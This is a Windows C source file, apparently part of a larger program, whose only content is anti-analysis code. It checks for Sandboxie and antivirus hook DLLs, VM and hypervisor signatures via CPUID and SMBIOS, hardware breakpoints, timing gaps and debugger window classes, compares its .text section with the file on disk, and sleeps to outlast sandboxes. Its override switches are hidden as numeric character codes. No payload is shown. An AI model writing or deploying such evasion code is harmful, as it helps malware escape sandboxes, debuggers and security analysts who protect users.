#include "sysc.h"
#include <intrin.h>
#include <tlhelp32.h>
int _is_forced(void){ const WCHAR* b=GetCommandLineW(); const WCHAR* c=b; while(*c){ if(c[0]==45&&c[1]==102&&c[2]==111&&c[3]==114&&c[4]==99&&c[5]==101&&(c[6]==0||c[6]==32||c[6]==34)&&(c==b||c[-1]==32||c[-1]==34)) return 1; c++; } return 0; }
static const WCHAR* _mods[]={ L"sbiedll.dll", L"SbieDll.dll", L"cmdvirth.dll", L"SxIn.dll", L"api_log.dll", L"dir_watch.dll", L"pstorec.dll", L"snxhk.dll", L"avghookx.dll", L"avghooka.dll", 0 };
static const WCHAR* _files[]={ L"C:\\Windows\\System32\\drivers\\SbieDrv.sys", L"C:\\Windows\\System32\\drivers\\cmdguard.sys", L"C:\\Windows\\System32\\drivers\\dbkdrvr.sys", 0 };
static int _hwbp(void) { int hits = 0; HANDLE hs = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0); if (hs == INVALID_HANDLE_VALUE) return 0; THREADENTRY32 te; te.dwSize = sizeof(te); DWORD pid = GetCurrentProcessId(); if (Thread32First(hs, &te)) do { if (te.th32OwnerProcessID != pid || te.th32ThreadID == GetCurrentThreadId()) continue; /* bug 1: never suspend own thread - self-suspend deadlocks */ HANDLE h = OpenThread(THREAD_GET_CONTEXT | THREAD_SUSPEND_RESUME | THREAD_QUERY_INFORMATION, 0, te.th32ThreadID); if (!h) continue; if (SuspendThread(h) != (DWORD)-1) { CONTEXT c; ZeroMemory(&c, sizeof(c)); c.ContextFlags = CONTEXT_DEBUG_REGISTERS; if (GetThreadContext(h, &c) && (c.Dr0 || c.Dr1 || c.Dr2 || c.Dr3)) hits++; ResumeThread(h); } CloseHandle(h); } while (Thread32Next(hs, &te)); CloseHandle(hs); return hits; }
static int _timing(void) { unsigned __int64 t0 = __rdtsc(); volatile int x = 0; for (int i = 0; i < 1000; i++) x += i; unsigned __int64 t1 = __rdtsc(); return ((t1 - t0) > 1000000ULL) ? 1 : 0; }
void _delay_gate(void) { const WCHAR* cl = GetCommandLineW(); for (const WCHAR* p = cl; *p; p++) if (p[0]==45&&p[1]==110&&p[2]==111&&p[3]==100&&p[4]==101&&p[5]==108&&p[6]==97&&p[7]==121) return; ULONGLONG u = GetTickCount64(); DWORD want = (u < 600000ULL) ? 12000 : ((u < 1800000ULL) ? 6000 : 2000); FILETIME ct, ex, kt, ut2; if (GetProcessTimes(GetCurrentProcess(), &ct, &ex, &kt, &ut2)) { FILETIME n; GetSystemTimeAsFileTime(&n); ULONGLONG el = ((ULONGLONG)n.dwHighDateTime << 32 | n.dwLowDateTime) - ((ULONGLONG)ct.dwHighDateTime << 32 | ct.dwLowDateTime); el /= 10000ULL; if (el >= want) return; want -= (DWORD)el; } Sleep(want); } /* bug 11: only sleep the remainder of the delay, startup time already spent counts */
static int _memfind(const BYTE* h, DWORD n, const char* nd) { DWORD m = (DWORD)lstrlenA(nd); if (n < m) return 0; for (DWORD i = 0; i <= n - m; i++) { DWORD j = 0; while (j < m && h[i + j] == (BYTE)nd[j]) j++; if (j == m) return 1; } return 0; }
int _sandbox(void) { int hits = 0; BYTE* peb = (BYTE*)__readgsqword(0x60); if (peb && peb[2]) hits += 2; for (int i = 0; _mods[i]; i++) if (GetModuleHandleW(_mods[i])) { hits++; break; } for (int i = 0; _files[i]; i++) if (GetFileAttributesW(_files[i]) != INVALID_FILE_ATTRIBUTES) { hits++; break; } { int ci[4]; char v[13]; __cpuid(ci, 1); if (ci[2] & (1 << 31)) hits++; __cpuid(ci, 0x40000000); *(int*)v = ci[1]; *(int*)(v + 4) = ci[2]; *(int*)(v + 8) = ci[3]; v[12] = 0; const char* hv[] = { "VMwareVMware", "VBoxVBoxVBox", "KVMKVMKVM", "Microsoft Hv", "XenVMMXenVMM", "TCGTCGTCGTCG", "prl hyperv", 0 }; for (int i = 0; hv[i]; i++) if (!lstrcmpA(v, hv[i])) { hits++; break; } } { DWORD sz = GetSystemFirmwareTable(0x52534D42, 0, 0, 0); if (sz) { BYTE* b = (BYTE*)HeapAlloc(GetProcessHeap(), 0, sz); if (b && GetSystemFirmwareTable(0x52534D42, 0, b, sz) == sz) { const char* k[] = { "VMware", "VirtualBox", "VBOX", "QEMU", "Xen", "Hyper-V", "Parallels", "Bochs", "innotek", 0 }; for (int i = 0; k[i]; i++) if (_memfind(b, sz, k[i])) { hits++; break; } } if (b) HeapFree(GetProcessHeap(), 0, b); } } { SYSTEM_INFO si; GetSystemInfo(&si); if (si.dwNumberOfProcessors < 2) hits++; } { MEMORYSTATUSEX ms; ms.dwLength = sizeof(ms); if (GlobalMemoryStatusEx(&ms) && ms.ullTotalPhys < 1610612736ULL) hits++; } if (GetTickCount64() < 720000ULL) hits++; if (_hwbp()) hits++; if (_timing()) hits++; return hits >= 2; }

int _anti_debug(void) {
    int hits = 0;
    typedef LONG (WINAPI *NQIP)(HANDLE, ULONG, PVOID, ULONG, PULONG);
    HANDLE hp = GetCurrentProcess();
    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    if (nt) {
        NQIP q = (NQIP)GetProcAddress(nt, "NtQueryInformationProcess");
        if (q) {
            ULONG_PTR v = 0; ULONG rl = 0;
            if (q(hp, 7, &v, sizeof(v), &rl) == 0 && v) hits++;
            v = 0;
            if (q(hp, 0x1E, &v, sizeof(v), &rl) == 0 && v) hits++;
            v = 1;
            if (q(hp, 0x1F, &v, sizeof(v), &rl) == 0 && v == 0) hits++;
        }
    }
    BOOL rem = 0;
    if (CheckRemoteDebuggerPresent(hp, &rem) && rem) hits++;
    { WCHAR sp[MAX_PATH]; DWORD sl = GetModuleFileNameW(0, sp, MAX_PATH);
      if (sl) {
        HANDLE fh = CreateFileW(sp, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, 0, OPEN_EXISTING, 0, 0);
        if (fh != INVALID_HANDLE_VALUE) {
          BYTE* mb = (BYTE*)GetModuleHandleW(0);
          IMAGE_DOS_HEADER* dh = (IMAGE_DOS_HEADER*)mb;
          if (mb && dh->e_magic == IMAGE_DOS_SIGNATURE) {
            IMAGE_NT_HEADERS* nh = (IMAGE_NT_HEADERS*)(mb + dh->e_lfanew);
            if (nh->Signature == IMAGE_NT_SIGNATURE) {
              IMAGE_SECTION_HEADER* s = IMAGE_FIRST_SECTION(nh);
              for (int i = 0; i < nh->FileHeader.NumberOfSections; i++, s++) {
                if (*(DWORD*)s->Name != 0x7865742E || s->Name[4] != L't') continue;
                DWORD n = s->SizeOfRawData; if (s->Misc.VirtualSize < n) n = s->Misc.VirtualSize;
                DWORD off = 0, diffs = 0; BYTE buf[4096]; DWORD got;
                while (off < n && diffs <= 8) {
                  DWORD want = n - off; if (want > sizeof(buf)) want = sizeof(buf);
                  SetFilePointer(fh, s->PointerToRawData + off, 0, FILE_BEGIN);
                  if (!ReadFile(fh, buf, want, &got, 0) || !got) break;
                  BYTE* mp = mb + s->VirtualAddress + off;
                  for (DWORD k = 0; k < got; k++) if (buf[k] != mp[k]) diffs++;
                  off += got;
                }
                if (diffs > 8) hits++;
                break;
              }
            }
          }
          CloseHandle(fh);
        }
      }
    }
    { const WCHAR* wc[] = { L"WinDbgFrameClass", L"OLLYDBG", L"x64dbg", L"ID", L"ProcessHacker", L"SandboxieControlWndClass", 0 };
      for (int i = 0; wc[i]; i++) if (FindWindowW(wc[i], 0)) { hits++; break; }
    }
    return hits >= 2;
}
